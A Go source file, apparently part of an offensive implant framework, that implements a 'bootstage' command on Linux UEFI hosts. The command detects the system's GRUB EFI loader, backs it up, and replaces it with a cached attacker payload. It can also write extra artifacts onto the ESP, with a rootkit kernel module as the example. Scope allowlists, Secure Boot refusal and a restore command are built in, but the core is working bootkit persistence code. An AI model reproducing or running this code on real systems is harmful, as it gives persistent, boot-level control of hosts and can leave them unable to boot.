//go:build linux && !nocap_bof

package command

import (
	"flag"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"

	"internal/sync-mesh/pkg/scope"
)

// bootstage_linux.go is the Linux/UEFI orchestrator for the ESP bootloader swap.
// It supplies the environment preflight (UEFI present, root, Secure Boot state),
// the distro-aware bootloader autodetect, and the engagement scope gate, then
// hands the actual byte movement to the OS-independent primitives in
// bootstage_swap.go.

// Overridable so an integration test can point the preflight at a fixture tree
// instead of the real firmware/ESP paths.
var (
	espCandidateTargets = []string{
		"/boot/efi/EFI/ubuntu/grubx64.efi",
		"/boot/efi/EFI/debian/grubx64.efi",
		"/boot/efi/EFI/fedora/grubx64.efi",
		"/boot/efi/EFI/centos/grubx64.efi",
		"/boot/efi/EFI/rocky/grubx64.efi",
		"/boot/efi/EFI/almalinux/grubx64.efi",
		"/boot/efi/EFI/BOOT/BOOTX64.EFI", // removable-media / fallback path
	}
	efiFirmwareDir    = "/sys/firmware/efi"
	secureBootVarPath = "/sys/firmware/efi/efivars/SecureBoot-8be4df61-93ca-11d2-aa0d-00e098032b8c"
)

// bootstageExtras collects repeated --extra <cache-id>:<esp-path> flags.
type bootstageExtras []string

func (e *bootstageExtras) String() string { return strings.Join(*e, ",") }
func (e *bootstageExtras) Set(v string) error {
	*e = append(*e, v)
	return nil
}

func uefiPresent() bool {
	fi, err := os.Stat(efiFirmwareDir)
	return err == nil && fi.IsDir()
}

// secureBootState reads the SecureBoot UEFI variable. known=false when it cannot
// be read (treated as "unknown", never silently as "off").
func secureBootState() (enabled, known bool) {
	b, err := os.ReadFile(secureBootVarPath)
	if err != nil {
		return false, false
	}
	return parseSecureBootVar(b)
}

// detectTarget returns the first existing candidate bootloader path, or "".
func detectTarget() string {
	for _, p := range espCandidateTargets {
		if fileExists(p) {
			return p
		}
	}
	return ""
}

// espMount best-effort reports the ESP mountpoint from /proc/mounts (first vfat
// mount), defaulting to /boot/efi. Informational only (status output).
func espMount() string {
	b, err := os.ReadFile("/proc/mounts")
	if err != nil {
		return "/boot/efi"
	}
	for _, line := range strings.Split(string(b), "\n") {
		f := strings.Fields(line)
		if len(f) >= 3 && f[2] == "vfat" {
			return f[1]
		}
	}
	return "/boot/efi"
}

// bootstageLocalIdentities returns this host's names/IPs for the scope check.
// It is localScopeIdentities (helpers_shared.go), kept as a named wrapper so
// this file's three call sites still read as ESP-local prose; the shared helper
// is ungated because `rly deliver` is in another capability group and needs the
// same answer. See localScopeIdentities for why loopback is excluded.
func bootstageLocalIdentities() []string { return localScopeIdentities() }

// bootstageScopeCheck enforces the engagement scope for a destructive ESP op.
// Empty scope → warning-not-refusal (returns a warning, proceeds). A non-empty
// scope is default-deny: this host must match by name or IP or the op is refused.
func bootstageScopeCheck(scopeCSV string) (warning string, err error) {
	scopeCSV = strings.TrimSpace(scopeCSV)
	if scopeCSV == "" {
		return "no engagement scope set — ESP write ran unguarded (set --scope to a default-deny allowlist that includes this host)", nil
	}
	var entries []string
	for _, e := range strings.Split(scopeCSV, ",") {
		if e = strings.TrimSpace(e); e != "" {
			entries = append(entries, e)
		}
	}
	g, err := scope.NewGuard(entries)
	if err != nil {
		return "", err
	}
	for _, id := range bootstageLocalIdentities() {
		if g.Allows(id) {
			return "", nil
		}
	}
	return "", fmt.Errorf("this host is not in --scope (%s) — refusing the ESP write (default-deny). Add this host's name/IP to the scope allowlist", scopeCSV)
}

// bootstageStatus is the read-only inventory: UEFI/root/Secure-Boot state, ESP
// mount, and every candidate bootloader that exists (with a backup/deployed
// indicator). No scope needed — it changes nothing.
func bootstageStatus(args []string) (string, error) {
	fs := flag.NewFlagSet("bootstage status", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	target := fs.String("target", "", "")
	if err := fs.Parse(args); err != nil {
		return "", fmt.Errorf("bootstage status: %w", err)
	}

	var b strings.Builder
	fmt.Fprintf(&b, "ESP bootloader status\n")
	fmt.Fprintf(&b, "  UEFI firmware : %v\n", uefiPresent())
	fmt.Fprintf(&b, "  root (euid=0) : %v (euid=%d)\n", os.Geteuid() == 0, os.Geteuid())
	fmt.Fprintf(&b, "  ESP mount     : %s\n", espMount())
	if en, known := secureBootState(); !known {
		fmt.Fprintf(&b, "  Secure Boot   : unknown (could not read the efivar)\n")
	} else {
		fmt.Fprintf(&b, "  Secure Boot   : %v%s\n", en, map[bool]string{true: "  ⚠ unsigned payloads will NOT boot", false: ""}[en])
	}

	targets := espCandidateTargets
	if t := strings.TrimSpace(*target); t != "" {
		targets = []string{t}
	}
	fmt.Fprintf(&b, "  bootloaders   :\n")
	found := false
	for _, t := range targets {
		if !fileExists(t) {
			continue
		}
		found = true
		sum, _ := fileSHA256(t)
		bak := t + ".original"
		deployed := fileExists(bak)
		fmt.Fprintf(&b, "    %s  sha256=%s\n", t, short(sum))
		if deployed {
			bsum, _ := fileSHA256(bak)
			fmt.Fprintf(&b, "      ↳ backup present at %s (sha256=%s) → looks DEPLOYED (restore with `bootstage restore`)\n", bak, short(bsum))
		}
	}
	if !found {
		fmt.Fprintf(&b, "    (none of the known paths exist — pass --target for an exotic ESP layout)\n")
	}
	return strings.TrimRight(b.String(), "\n"), nil
}

// bootstageDeploy performs the scope- and Secure-Boot-gated swap.
func bootstageDeploy(args []string) (string, error) {
	fs := flag.NewFlagSet("bootstage deploy", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	cacheID := fs.String("cache-id", "", "")
	target := fs.String("target", "", "")
	backup := fs.String("backup", "", "")
	scopeCSV := fs.String("scope", "", "")
	allowSB := fs.Bool("allow-secureboot", false, "")
	force := fs.Bool("force", false, "")
	dryRun := fs.Bool("dry-run", false, "")
	var extras bootstageExtras
	fs.Var(&extras, "extra", "")
	if err := fs.Parse(args); err != nil {
		return "", fmt.Errorf("bootstage deploy: %w", err)
	}
	if strings.TrimSpace(*cacheID) == "" {
		return "", fmt.Errorf("bootstage deploy: --cache-id required (operator: preload the signed payload via `bof-preload <b64-efi>` or the armory first)")
	}

	var warnings []string

	if !uefiPresent() {
		return "", fmt.Errorf("bootstage deploy: no UEFI firmware (%s absent) — a legacy-BIOS host has no ESP to stage onto", efiFirmwareDir)
	}
	if os.Geteuid() != 0 && !*dryRun {
		return "", fmt.Errorf("bootstage deploy: root required to write the ESP (euid=%d)", os.Geteuid())
	}

	payload, ok := bofCache.Fetch(*cacheID)
	if !ok {
		return "", fmt.Errorf("bootstage deploy: no cached payload with id %s — preload it first (`bof-preload <b64-efi>` or via the armory)", *cacheID)
	}
	if requireSignedBOFs.Load() && !bofCache.IsVerified(*cacheID) {
		return "", fmt.Errorf("bootstage deploy: payload %s is unsigned and this rascal enforces --require-signed-bofs", *cacheID)
	}
	if !bofCache.IsVerified(*cacheID) {
		warnings = append(warnings, "payload is UNSIGNED (rascal not enforcing --require-signed-bofs) — provenance unverified")
	}
	if len(payload) < 2 || payload[0] != 'M' || payload[1] != 'Z' {
		warnings = append(warnings, "payload does not start with the PE 'MZ' magic — a UEFI application is a PE image; this may be the wrong artifact (proceeding: warnings-not-refusals)")
	}

	// Secure Boot latch (P5 blast-radius): an unsigned/foreign loader bricks boot.
	if en, known := secureBootState(); known && en {
		if !*allowSB {
			return "", fmt.Errorf("bootstage deploy: Secure Boot is ENABLED — an unsigned/foreign bootloader will fail to boot and can brick the host. Refusing by default; pass --allow-secureboot only if your payload is validly signed for this machine's key set")
		}
		warnings = append(warnings, "Secure Boot is ENABLED and --allow-secureboot was set — if the payload is not signed for this machine's keys, the host will FAIL TO BOOT")
	} else if !known {
		warnings = append(warnings, "Secure Boot state could not be read — verify manually; if it is on, an unsigned payload will not boot")
	}

	if w, err := bootstageScopeCheck(*scopeCSV); err != nil {
		return "", err
	} else if w != "" {
		warnings = append(warnings, w)
	}

	tgt := strings.TrimSpace(*target)
	if tgt == "" {
		if tgt = detectTarget(); tgt == "" {
			return "", fmt.Errorf("bootstage deploy: could not autodetect the ESP bootloader — pass --target (e.g. /boot/efi/EFI/<distro>/grubx64.efi)")
		}
	}
	bak := strings.TrimSpace(*backup)
	if bak == "" {
		bak = tgt + ".original"
	}

	summary, err := backupThenSwap(tgt, bak, payload, *force, *dryRun)
	if err != nil {
		return "", err
	}

	var extraSummaries []string
	for _, e := range extras {
		es, eerr := bootstageDeployExtra(e, *force, *dryRun)
		if eerr != nil {
			// Extras are best-effort; report honestly, do not unwind the main
			// swap (the bootloader is the load-bearing artifact).
			extraSummaries = append(extraSummaries, fmt.Sprintf("extra %q FAILED: %v", e, eerr))
			continue
		}
		extraSummaries = append(extraSummaries, es)
	}

	return bootstageReport(summary, extraSummaries, warnings), nil
}

// bootstageDeployExtra stages one additional artifact (e.g. the rootkit .ko) as
// <cache-id>:<absolute-esp-path>, signature-enforced like the main payload.
func bootstageDeployExtra(spec string, force, dryRun bool) (string, error) {
	p := strings.SplitN(spec, ":", 2)
	if len(p) != 2 || p[0] == "" || p[1] == "" {
		return "", fmt.Errorf("bad --extra %q (want <cache-id>:<esp-path>)", spec)
	}
	id, dest := p[0], p[1]
	if !filepath.IsAbs(dest) {
		return "", fmt.Errorf("extra dest must be an absolute path, got %q", dest)
	}
	data, ok := bofCache.Fetch(id)
	if !ok {
		return "", fmt.Errorf("no cached payload with id %s", id)
	}
	if requireSignedBOFs.Load() && !bofCache.IsVerified(id) {
		return "", fmt.Errorf("payload %s is unsigned; rascal enforces --require-signed-bofs", id)
	}
	if fileExists(dest) && !force {
		return "", fmt.Errorf("%s already exists (use --force to overwrite)", dest)
	}
	if dryRun {
		return fmt.Sprintf("[dry-run] would write extra %d B → %s", len(data), dest), nil
	}
	if err := os.MkdirAll(filepath.Dir(dest), 0o755); err != nil {
		return "", err
	}
	if err := writeAtomic(dest, data, 0o644); err != nil {
		return "", err
	}
	return fmt.Sprintf("wrote extra %d B → %s", len(data), dest), nil
}

// bootstageRestore reverses a swap from the backup, scope-gated.
func bootstageRestore(args []string) (string, error) {
	fs := flag.NewFlagSet("bootstage restore", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	target := fs.String("target", "", "")
	backup := fs.String("backup", "", "")
	scopeCSV := fs.String("scope", "", "")
	dryRun := fs.Bool("dry-run", false, "")
	if err := fs.Parse(args); err != nil {
		return "", fmt.Errorf("bootstage restore: %w", err)
	}

	if !uefiPresent() {
		return "", fmt.Errorf("bootstage restore: no UEFI firmware (%s absent)", efiFirmwareDir)
	}
	if os.Geteuid() != 0 && !*dryRun {
		return "", fmt.Errorf("bootstage restore: root required to write the ESP (euid=%d)", os.Geteuid())
	}
	if _, err := bootstageScopeCheck(*scopeCSV); err != nil {
		return "", err
	}

	tgt := strings.TrimSpace(*target)
	if tgt == "" {
		if tgt = detectTarget(); tgt == "" {
			return "", fmt.Errorf("bootstage restore: could not autodetect the ESP bootloader — pass --target")
		}
	}
	bak := strings.TrimSpace(*backup)
	if bak == "" {
		bak = tgt + ".original"
	}
	summary, err := restoreFromBackup(tgt, bak, *dryRun)
	if err != nil {
		return "", err
	}
	return summary, nil
}

// bootstageReport assembles the success summary, extra lines, warnings, and the
// mandatory honesty tail into the operator-facing result.
func bootstageReport(summary string, extras, warnings []string) string {
	var b strings.Builder
	b.WriteString(summary)
	for _, e := range extras {
		b.WriteString("\n  • " + e)
	}
	for _, w := range warnings {
		b.WriteString("\n⚠ " + w)
	}
	b.WriteString("\n\nHONESTY: the bytes are staged on the ESP, but whether the host actually boots the payload and chains its next stage is UNVERIFIED by the rascal — validate on your own hardware / OVMF. This is disk-persistent (contra P4, ephemeral-by-default). Remove with `bootstage restore`.")
	return b.String()
}

func short(sum string) string {
	if len(sum) > 16 {
		return sum[:16]
	}
	if sum == "" {
		return "-"
	}
	return sum
}
